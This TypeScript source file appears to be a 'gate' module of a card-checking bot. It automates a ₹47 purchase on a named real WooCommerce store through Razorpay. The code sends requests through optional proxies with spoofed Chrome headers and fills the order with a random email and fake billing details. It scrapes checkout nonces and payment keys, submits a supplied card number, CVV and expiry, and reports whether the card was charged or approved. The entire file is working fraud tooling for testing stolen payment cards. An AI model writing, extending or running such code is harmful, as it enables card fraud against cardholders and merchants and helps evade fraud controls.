import type { GateModule } from "@/models/gate";
import { classifyPayload, responses } from "@/gates/razorpay/responses";
import {
  createClientFingerprint,
  createRazorpayClient,
  fetchCheckoutSession,
  fetchForex,
  fetchIin,
} from "@/gates/razorpay/client";
import { randomEmail } from "@/gates/razorpay/fingerprint";
import type { RazorpayOrder } from "@/gates/razorpay/client";

const baseUrl = "https://growdrill.com";
const stepUrl = `${baseUrl}/step/business-coach-checkout/`;
const productId = 5289;
const fallbackAmount = 4700;
const userAgent =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/159.0.0.0 Safari/537.36";

type CookieJar = Map<string, string>;

function mergeCookies(jar: CookieJar, headers: Headers): void {
  const raw = headers.getSetCookie ? headers.getSetCookie() : [];
  const values =
    raw.length > 0
      ? raw
      : headers.get("set-cookie")
        ? [headers.get("set-cookie") as string]
        : [];
  for (const value of values) {
    const pair = value.split(";")[0]?.trim();
    if (!pair) continue;
    const eq = pair.indexOf("=");
    if (eq <= 0) continue;
    const name = pair.slice(0, eq);
    const cookieValue = pair.slice(eq + 1);
    if (!cookieValue || cookieValue === "deleted") {
      jar.delete(name);
      continue;
    }
    jar.set(name, cookieValue);
  }
}

function cookieHeader(jar: CookieJar): string {
  return [...jar.entries()].map(([k, v]) => `${k}=${v}`).join("; ");
}

function browserHeaders(extra: Record<string, string> = {}): Record<string, string> {
  return {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "cache-control": "no-cache",
    pragma: "no-cache",
    "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Windows"',
    "user-agent": userAgent,
    ...extra,
  };
}

function extractTotalMinor(html: string): number | undefined {
  const match = html.match(/Total:[\s\S]{0,400}?<\/span>([\d,]+\.\d{2})<\/span>/);
  if (!match?.[1]) return undefined;
  const value = Number(match[1].replace(/,/g, ""));
  if (!Number.isFinite(value) || value <= 0) return undefined;
  return Math.round(value * 100);
}

function extractCheckoutVars(html: string): Record<string, unknown> | undefined {
  const match = html.match(/razorpay_wc_checkout_vars\s*=\s*(\{[\s\S]*?\})\s*;?\s*(?:\(function|$)/);
  if (!match?.[1]) return undefined;
  try {
    return JSON.parse(match[1]) as Record<string, unknown>;
  } catch {
    return undefined;
  }
}

export const gate: GateModule = {
  command: "rgd",
  category: "charge",
  async check({ card, parsedProxy, fetch: nativeFetch }) {
    const jar: CookieJar = new Map();
    const proxyUrl = parsedProxy?.url;

    const proxiedFetch = async (input: string, init: RequestInit = {}): Promise<Response> => {
      if (!proxyUrl) {
        return nativeFetch(input, init);
      }
      return nativeFetch(input, { ...init, proxy: proxyUrl } as RequestInit & { proxy: string });
    };

    try {
      const seedResponse = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/cart`, {
        headers: { accept: "application/json", "user-agent": userAgent },
      });
      mergeCookies(jar, seedResponse.headers);
      const addNonce = seedResponse.headers.get("nonce") ?? "";
      await seedResponse.text();

      const addResponse = await proxiedFetch(`${baseUrl}/wp-json/wc/store/v1/cart/add-item`, {
        method: "POST",
        headers: {
          accept: "application/json",
          "accept-language": "en-US,en;q=0.9",
          "content-type": "application/json",
          nonce: addNonce,
          origin: baseUrl,
          referer: stepUrl,
          "user-agent": userAgent,
          cookie: cookieHeader(jar),
        },
        body: JSON.stringify({ id: productId, quantity: 1 }),
      });
      mergeCookies(jar, addResponse.headers);
      await addResponse.text();
      if (addResponse.status >= 400) {
        return responses.error("Add to cart failed");
      }

      const stepResponse = await proxiedFetch(stepUrl, {
        headers: browserHeaders({
          referer: stepUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, stepResponse.headers);
      const stepHtml = await stepResponse.text();
      if (stepResponse.status >= 400) {
        return responses.error("Checkout page unavailable");
      }

      const checkoutNonce =
        /name="woocommerce-process-checkout-nonce"\s+value="([a-zA-Z0-9]+)"/.exec(stepHtml)?.[1] ??
        /woocommerce-process-checkout-nonce[^>]*value="([a-zA-Z0-9]+)"/.exec(stepHtml)?.[1] ??
        "";
      const flowId = /name="_wcf_flow_id"[^>]*value="(\d+)"/.exec(stepHtml)?.[1] ?? "";
      const checkoutId = /name="_wcf_checkout_id"[^>]*value="(\d+)"/.exec(stepHtml)?.[1] ?? "";
      const bumpProductId = /wcf-bump-product-id"\s+value="([^"]*)"/.exec(stepHtml)?.[1] ?? "";
      if (!checkoutNonce || !flowId || !checkoutId) {
        return responses.error("Checkout data not found");
      }

      const email = randomEmail();
      const orderBody = new URLSearchParams({
        billing_email: email,
        wc_order_attribution_source_type: "typein",
        wc_order_attribution_referrer: stepUrl,
        wc_order_attribution_utm_campaign: "(none)",
        wc_order_attribution_utm_source: "(direct)",
        wc_order_attribution_utm_medium: "(none)",
        wc_order_attribution_utm_content: "(none)",
        wc_order_attribution_utm_id: "(none)",
        wc_order_attribution_utm_term: "(none)",
        wc_order_attribution_utm_source_platform: "(none)",
        wc_order_attribution_utm_creative_format: "(none)",
        wc_order_attribution_utm_marketing_tactic: "(none)",
        wc_order_attribution_session_entry: stepUrl,
        wc_order_attribution_session_pages: "1",
        wc_order_attribution_session_count: "1",
        wc_order_attribution_user_agent: userAgent,
        billing_first_name: "royo",
        billing_last_name: "S",
        billing_country: "IN",
        billing_address_1: "99, Promenade Road",
        billing_city: "Bangalore",
        billing_state: "KA",
        billing_postcode: "560033",
        billing_phone: "+16000890771",
        _wcf_flow_id: flowId,
        _wcf_checkout_id: checkoutId,
        payment_method: "razorpay",
        "woocommerce-process-checkout-nonce": checkoutNonce,
        _wp_http_referer: "/step/business-coach-checkout/?wc-ajax=update_order_review",
        wcf_bump_product_id: bumpProductId,
        _wcf_bump_products: "",
      });

      const orderResponse = await proxiedFetch(
        `${baseUrl}/?wc-ajax=checkout&wcf_checkout_id=${checkoutId}`,
        {
          method: "POST",
          headers: {
            accept: "application/json, text/javascript, */*; q=0.01",
            "accept-language": "en-US,en;q=0.9",
            "cache-control": "no-cache",
            "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
            origin: baseUrl,
            pragma: "no-cache",
            referer: stepUrl,
            "sec-ch-ua": '"Google Chrome";v="159", "Not/A)Brand";v="8", "Chromium";v="159"',
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "empty",
            "sec-fetch-mode": "cors",
            "sec-fetch-site": "same-origin",
            "user-agent": userAgent,
            "x-requested-with": "XMLHttpRequest",
            cookie: cookieHeader(jar),
          },
          body: orderBody.toString(),
        },
      );
      mergeCookies(jar, orderResponse.headers);
      const orderText = await orderResponse.text();
      let orderPayload: unknown;
      try {
        orderPayload = JSON.parse(orderText) as unknown;
      } catch {
        return responses.error("Invalid checkout response");
      }

      const redirectUrl =
        orderPayload && typeof orderPayload === "object"
          ? (orderPayload as Record<string, unknown>).redirect
          : undefined;
      if (typeof redirectUrl !== "string" || !redirectUrl) {
        const classified = classifyPayload(orderPayload);
        if (classified.status === "declined" && classified.response === "Declined") {
          return responses.error("Store checkout failed");
        }
        return classified;
      }

      const payPageResponse = await proxiedFetch(redirectUrl, {
        headers: browserHeaders({
          referer: stepUrl,
          cookie: cookieHeader(jar),
          "upgrade-insecure-requests": "1",
        }),
        redirect: "follow",
      });
      mergeCookies(jar, payPageResponse.headers);
      const payPageHtml = await payPageResponse.text();
      if (payPageResponse.status >= 400) {
        return responses.error("Payment page unavailable");
      }

      let checkoutVars = extractCheckoutVars(payPageHtml);
      if (!checkoutVars) {
        const scriptMatches = payPageHtml.matchAll(/<script[^>]+src="([^"]+)"[^>]*>/g);
        for (const scriptMatch of scriptMatches) {
          const scriptUrl = scriptMatch[1] ?? "";
          if (!scriptUrl.includes("litespeed")) continue;
          try {
            const scriptResponse = await proxiedFetch(scriptUrl, {
              headers: browserHeaders({
                accept: "*/*",
                referer: redirectUrl,
                "sec-fetch-dest": "script",
                "sec-fetch-mode": "no-cors",
                "sec-fetch-site": "same-origin",
                "user-agent": userAgent,
              }),
              redirect: "follow",
            });
            const scriptText = await scriptResponse.text();
            checkoutVars = extractCheckoutVars(scriptText);
            if (checkoutVars) break;
          } catch {
            void 0;
          }
        }
      }
      if (!checkoutVars) {
        return responses.error("Razorpay checkout data not found");
      }

      const razorpayOrderId =
        typeof checkoutVars.order_id === "string" ? checkoutVars.order_id : undefined;
      const razorpayKey =
        typeof checkoutVars.key === "string" ? checkoutVars.key : undefined;
      const currency =
        typeof checkoutVars.currency === "string" ? checkoutVars.currency : "INR";
      const amountMinor = extractTotalMinor(payPageHtml) ?? fallbackAmount;
      if (!razorpayOrderId || !razorpayKey) {
        return responses.error("Razorpay order details not found");
      }

      const order: RazorpayOrder = {
        id: razorpayOrderId,
        amount: amountMinor,
        currency,
      };

      const fingerprint = createClientFingerprint();
      const session = await fetchCheckoutSession(nativeFetch, proxyUrl, fingerprint);
      const iin = await fetchIin(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order.id,
        session.sessionToken,
        card.number,
      );
      const forex = await fetchForex(
        nativeFetch,
        proxyUrl,
        fingerprint,
        order,
        session.sessionToken,
        razorpayKey,
        iin,
      );

      const client = await createRazorpayClient({
        fetch: nativeFetch,
        proxyUrl,
        order,
        sessionToken: session.sessionToken,
        keyId: razorpayKey,
        fingerprint,
        checkoutId: fingerprint.deviceId,
        iin,
        forex,
      });

      const payment = await client.pay({
        number: card.number,
        cvv: card.cvv,
        month: card.month,
        year: card.year,
      });

      if (payment.kind === "success") {
        return responses.charged("Charged ₹47");
      }
      if (payment.kind === "auth") {
        const auth = await client.completeAuth(payment.authUrl, payment.paymentId);
        if (auth.kind === "success") {
          return responses.charged("Charged ₹47");
        }
        if (auth.kind === "challenge") {
          return responses.approved(auth.description);
        }
        return classifyPayload({ error: { description: auth.description, reason: auth.reason } });
      }
      return classifyPayload({ error: { description: payment.description, reason: payment.reason } });
    } catch (error) {
      const message = error instanceof Error ? error.message : "Gate request failed";
      return responses.error(message);
    }
  },
};